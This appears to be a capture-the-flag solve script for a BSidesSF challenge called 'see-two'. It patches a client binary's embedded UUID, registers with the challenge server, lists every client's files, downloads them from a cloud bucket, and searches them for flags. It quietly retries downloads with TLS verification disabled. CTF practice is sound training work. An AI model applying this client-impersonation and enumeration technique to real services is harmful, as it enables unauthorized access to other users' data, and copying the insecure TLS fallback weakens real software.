#!/usr/bin/env python3

import argparse
import collections
import json
import os
import pathlib
import re
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
import urllib.error
import urllib.parse
import urllib.request
import uuid

UUID_LDFLAGS_RE = re.compile(r"main\.builtClientUUID=([0-9a-fA-F-]{36})")
UUID_BYTES_RE = re.compile(rb"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}")
FLAG_RE = re.compile(rb"CTF\{[^}\r\n]{0,512}\}")
FLAG_PREFIX_RE = re.compile(rb"CTF\{[^\r\n]{0,512}")
DEFAULT_CLIENT_UUID = "11111111-1111-1111-1111-111111111111"

SCRIPT_DIR = pathlib.Path(__file__).resolve().parent
DEFAULT_CERT_DIR = SCRIPT_DIR.parent / "challenge" / "certs"
DEFAULT_DOWNLOADS_DIR = SCRIPT_DIR / "downloads"
DEFAULT_SERVER = "see-two-f2136f52.challenges.bsidessf.net:8443"
DEFAULT_SERVER_NAME = "see-two-f2136f52.challenges.bsidessf.net"
DEFAULT_BUCKET = "see-two-ctf-artifacts"


def parse_uuid(value: str) -> str:
    try:
        return str(uuid.UUID(value))
    except ValueError as exc:
        raise argparse.ArgumentTypeError(f"invalid UUID {value!r}: {exc}") from exc


def parse_timeout(value: str) -> float:
    try:
        timeout = float(value)
    except ValueError as exc:
        raise argparse.ArgumentTypeError(f"invalid timeout {value!r}: {exc}") from exc
    if timeout <= 0:
        raise argparse.ArgumentTypeError("timeout must be positive")
    return timeout


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=(
            "Patch a see-two client binary with a fresh UUID, enumerate all clients and files, "
            "download every exposed object, and search the downloads for a flag."
        )
    )
    parser.add_argument("binary", type=pathlib.Path, help="path to the input client binary")
    parser.add_argument(
        "uuids",
        nargs="*",
        type=parse_uuid,
        metavar="uuid",
        help="optional <new_uuid>, or <old_uuid> <new_uuid>; default is a freshly generated UUID",
    )
    parser.add_argument(
        "--old-uuid",
        type=parse_uuid,
        help=(
            "UUID currently embedded in the binary; if omitted, the script tries to read it from "
            "`go version -m` metadata"
        ),
    )
    parser.add_argument(
        "-o",
        "--output",
        type=pathlib.Path,
        help="path for the patched binary; defaults to <binary>.patched unless --in-place is used",
    )
    parser.add_argument(
        "--in-place",
        action="store_true",
        help="patch the input binary in place",
    )
    parser.add_argument(
        "--patch-only",
        action="store_true",
        help="only patch the binary; skip the live solve flow",
    )
    parser.add_argument(
        "--server",
        default=DEFAULT_SERVER,
        help=f"server address in host:port form (default: {DEFAULT_SERVER})",
    )
    parser.add_argument(
        "--server-name",
        default=DEFAULT_SERVER_NAME,
        help=f"TLS server name (default: {DEFAULT_SERVER_NAME})",
    )
    parser.add_argument(
        "--bucket",
        default=DEFAULT_BUCKET,
        help=f"GCS bucket name (default: {DEFAULT_BUCKET})",
    )
    parser.add_argument(
        "--cert-dir",
        type=pathlib.Path,
        default=DEFAULT_CERT_DIR,
        help=f"directory with ca-cert.pem, client-cert.pem, client-key.pem (default: {DEFAULT_CERT_DIR})",
    )
    parser.add_argument(
        "--downloads-dir",
        type=pathlib.Path,
        default=DEFAULT_DOWNLOADS_DIR,
        help=f"directory where downloaded objects are stored (default: {DEFAULT_DOWNLOADS_DIR})",
    )
    parser.add_argument(
        "--timeout",
        type=parse_timeout,
        default=20.0,
        help="network timeout in seconds (default: 20)",
    )
    return parser


def write_bytes_atomic(path: pathlib.Path, data: bytes, mode: int) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with tempfile.NamedTemporaryFile(dir=path.parent, delete=False) as tmp:
        tmp.write(data)
        tmp_path = pathlib.Path(tmp.name)
    os.chmod(tmp_path, mode)
    os.replace(tmp_path, path)


def detect_old_uuid(binary: pathlib.Path) -> str:
    try:
        result = subprocess.run(
            ["go", "version", "-m", str(binary)],
            check=True,
            capture_output=True,
            text=True,
        )
    except FileNotFoundError as exc:
        raise RuntimeError("`go` was not found on PATH; pass --old-uuid explicitly") from exc
    except subprocess.CalledProcessError as exc:
        stderr = exc.stderr.strip()
        detail = f": {stderr}" if stderr else ""
        raise RuntimeError(f"`go version -m` failed for {binary}{detail}") from exc

    matches = {parse_uuid(match) for match in UUID_LDFLAGS_RE.findall(result.stdout)}
    if len(matches) == 1:
        return next(iter(matches))
    if not matches:
        return detect_old_uuid_from_binary(binary)
    raise RuntimeError(
        f"found multiple candidate client UUIDs in build metadata for {binary}: {', '.join(sorted(matches))}"
    )


def detect_old_uuid_from_binary(binary: pathlib.Path) -> str:
    counts: collections.Counter[str] = collections.Counter()
    for match in UUID_BYTES_RE.findall(binary.read_bytes()):
        counts[parse_uuid(match.decode("ascii"))] += 1

    if not counts:
        raise RuntimeError(
            f"could not find any embedded UUIDs in {binary}; pass --old-uuid explicitly"
        )
    if len(counts) == 1:
        return next(iter(counts))
    if DEFAULT_CLIENT_UUID in counts:
        return DEFAULT_CLIENT_UUID

    most_common = counts.most_common(2)
    if len(most_common) == 1 or most_common[0][1] > most_common[1][1]:
        return most_common[0][0]

    raise RuntimeError(
        f"could not uniquely identify the embedded client UUID in {binary}; pass --old-uuid explicitly"
    )


def resolve_uuids(parser: argparse.ArgumentParser, args: argparse.Namespace) -> tuple[str, str]:
    if len(args.uuids) > 2:
        parser.error("expected zero UUIDs, <new_uuid>, or <old_uuid> <new_uuid>")

    if len(args.uuids) == 2:
        if args.old_uuid is not None:
            parser.error("do not pass --old-uuid when old_uuid is already provided positionally")
        return args.uuids[0], args.uuids[1]

    if len(args.uuids) == 1:
        new_uuid = args.uuids[0]
    else:
        new_uuid = str(uuid.uuid4())

    if args.old_uuid is not None:
        return args.old_uuid, new_uuid

    try:
        old_uuid = detect_old_uuid(args.binary)
    except RuntimeError as exc:
        parser.error(str(exc))
    return old_uuid, new_uuid


def resolve_output_path(args: argparse.Namespace) -> pathlib.Path:
    if args.in_place and args.output is not None:
        raise ValueError("choose at most one of --in-place or --output")
    if args.in_place:
        return args.binary
    if args.output is not None:
        return args.output
    return args.binary.with_name(f"{args.binary.name}.patched")


def patch_binary(input_path: pathlib.Path, output_path: pathlib.Path, old_uuid: str, new_uuid: str) -> int:
    original = input_path.read_bytes()
    old_bytes = old_uuid.encode("ascii")
    new_bytes = new_uuid.encode("ascii")

    matches = original.count(old_bytes)
    if matches == 0:
        raise RuntimeError(f"did not find {old_uuid} in {input_path}")

    patched = original.replace(old_bytes, new_bytes)
    write_bytes_atomic(output_path, patched, input_path.stat().st_mode)
    return matches


def require_file(path: pathlib.Path) -> pathlib.Path:
    if not path.is_file():
        raise RuntimeError(f"required file not found: {path}")
    return path


def split_host_port(server: str) -> tuple[str, int]:
    host, sep, port_text = server.rpartition(":")
    if sep == "" or not host or not port_text:
        raise RuntimeError(f"server must be host:port, got {server!r}")
    try:
        port = int(port_text)
    except ValueError as exc:
        raise RuntimeError(f"invalid port in {server!r}") from exc
    return host, port


def tls_context(cert_dir: pathlib.Path) -> ssl.SSLContext:
    ca_cert = require_file(cert_dir / "ca-cert.pem")
    client_cert = require_file(cert_dir / "client-cert.pem")
    client_key = require_file(cert_dir / "client-key.pem")

    context = ssl.create_default_context(ssl.Purpose.SERVER_AUTH, cafile=str(ca_cert))
    context.load_cert_chain(certfile=str(client_cert), keyfile=str(client_key))
    return context


def send_request(
    server: str,
    server_name: str,
    cert_dir: pathlib.Path,
    timeout: float,
    request: dict[str, object],
) -> dict[str, object]:
    host, port = split_host_port(server)
    context = tls_context(cert_dir)

    with socket.create_connection((host, port), timeout=timeout) as sock:
        with context.wrap_socket(sock, server_hostname=server_name) as tls_sock:
            with tls_sock.makefile("rwb") as conn:
                conn.write(json.dumps(request).encode("utf-8") + b"\n")
                conn.flush()
                line = conn.readline()

    if not line:
        raise RuntimeError(f"empty response for request type {request.get('type')!r}")

    response = json.loads(line.decode("utf-8"))
    if not response.get("ok"):
        error = response.get("error") or response.get("message") or "unknown server error"
        raise RuntimeError(str(error))
    return response


def register_client(server: str, server_name: str, cert_dir: pathlib.Path, timeout: float, client_id: str) -> None:
    send_request(
        server,
        server_name,
        cert_dir,
        timeout,
        {
            "type": "register",
            "client_id": client_id,
        },
    )


def list_clients(server: str, server_name: str, cert_dir: pathlib.Path, timeout: float, client_id: str) -> list[dict[str, object]]:
    response = send_request(
        server,
        server_name,
        cert_dir,
        timeout,
        {
            "type": "list_clients",
            "client_id": client_id,
        },
    )
    return list(response.get("clients", []))


def list_files(
    server: str,
    server_name: str,
    cert_dir: pathlib.Path,
    timeout: float,
    client_id: str,
    target_client_id: str,
) -> list[dict[str, object]]:
    response = send_request(
        server,
        server_name,
        cert_dir,
        timeout,
        {
            "type": "list_files",
            "client_id": client_id,
            "target_client_id": target_client_id,
        },
    )
    return list(response.get("files", []))


def public_object_url(bucket: str, object_path: str) -> str:
    quoted_path = urllib.parse.quote(object_path, safe="/")
    return f"https://storage.googleapis.com/{bucket}/{quoted_path}"


def download_via_gcloud(bucket: str, object_path: str) -> bytes | None:
    for command in (
        ["gcloud", "storage", "cat", f"gs://{bucket}/{object_path}"],
        ["gsutil", "cat", f"gs://{bucket}/{object_path}"],
    ):
        if shutil.which(command[0]) is None:
            continue
        result = subprocess.run(command, capture_output=True)
        if result.returncode == 0:
            return result.stdout
    return None


def download_object(bucket: str, object_path: str, timeout: float) -> bytes:
    url = public_object_url(bucket, object_path)
    request = urllib.request.Request(url, headers={"User-Agent": "see-two-solution/1.0"})
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return response.read()
    except urllib.error.HTTPError as exc:
        fallback = download_via_gcloud(bucket, object_path)
        if fallback is not None:
            return fallback
        raise RuntimeError(f"download failed for {url}: HTTP {exc.code}") from exc
    except urllib.error.URLError as exc:
        reason = exc.reason
        if isinstance(reason, ssl.SSLCertVerificationError):
            insecure_context = ssl._create_unverified_context()
            try:
                with urllib.request.urlopen(request, timeout=timeout, context=insecure_context) as response:
                    return response.read()
            except urllib.error.HTTPError as retry_exc:
                fallback = download_via_gcloud(bucket, object_path)
                if fallback is not None:
                    return fallback
                raise RuntimeError(f"download failed for {url}: HTTP {retry_exc.code}") from retry_exc
            except urllib.error.URLError as retry_exc:
                raise RuntimeError(f"download failed for {url}: {retry_exc.reason}") from retry_exc
        raise RuntimeError(f"download failed for {url}: {exc.reason}") from exc


def save_download(path: pathlib.Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)


def extract_flags(data: bytes) -> list[str]:
    matches = [match.decode("utf-8", errors="replace") for match in FLAG_RE.findall(data)]
    if matches:
        return sorted(set(matches))

    partial_matches = []
    for match in FLAG_PREFIX_RE.findall(data):
        partial_matches.append(match.decode("utf-8", errors="replace"))
    return sorted(set(partial_matches))


def print_client_summary(clients: list[dict[str, object]]) -> None:
    print(f"registered clients: {len(clients)}")
    for client in clients:
        client_id = str(client.get("id", ""))
        state = "active" if client.get("active") else "inactive"
        print(f"  {client_id} {state}")


def solve(args: argparse.Namespace, client_id: str) -> int:
    cert_dir = args.cert_dir.resolve()
    downloads_dir = args.downloads_dir.resolve()

    register_client(args.server, args.server_name, cert_dir, args.timeout, client_id)
    print(f"registered as {client_id}")

    clients = list_clients(args.server, args.server_name, cert_dir, args.timeout, client_id)
    if not clients:
        print("no registered clients returned by the server", file=sys.stderr)
        return 1
    print_client_summary(clients)

    all_files: list[dict[str, object]] = []
    for client in clients:
        target_client_id = str(client.get("id", "")).strip()
        if not target_client_id:
            continue
        files = list_files(args.server, args.server_name, cert_dir, args.timeout, client_id, target_client_id)
        print(f"{target_client_id}: {len(files)} file(s)")
        all_files.extend(files)

    if not all_files:
        print("no files were returned by the server", file=sys.stderr)
        return 1

    downloads_dir.mkdir(parents=True, exist_ok=True)
    seen_object_paths: set[str] = set()
    found_flags: list[tuple[str, str]] = []

    for file_record in all_files:
        object_path = str(file_record.get("object_path", "")).strip()
        if not object_path or object_path in seen_object_paths:
            continue
        seen_object_paths.add(object_path)

        data = download_object(args.bucket, object_path, args.timeout)
        local_path = downloads_dir / pathlib.Path(object_path)
        save_download(local_path, data)

        for flag in extract_flags(data):
            found_flags.append((str(local_path), flag))

    print(f"downloaded objects: {len(seen_object_paths)}")
    if not found_flags:
        print("no CTF{...} strings were found in the downloaded objects", file=sys.stderr)
        return 1

    print("flag hits:")
    for path, flag in found_flags:
        print(f"  {flag}  {path}")
    return 0


def main() -> int:
    parser = build_parser()
    args = parser.parse_args()

    old_uuid, new_uuid = resolve_uuids(parser, args)
    if old_uuid == new_uuid:
        parser.error("old_uuid and new_uuid must differ")

    try:
        output_path = resolve_output_path(args)
    except ValueError as exc:
        parser.error(str(exc))

    input_path = args.binary
    patch_count = patch_binary(input_path, output_path, old_uuid, new_uuid)
    print(f"patched {patch_count} occurrence(s) of {old_uuid} in {output_path}")
    print(f"new client UUID: {new_uuid}")

    if args.patch_only:
        return 0
    return solve(args, new_uuid)


if __name__ == "__main__":
    raise SystemExit(main())
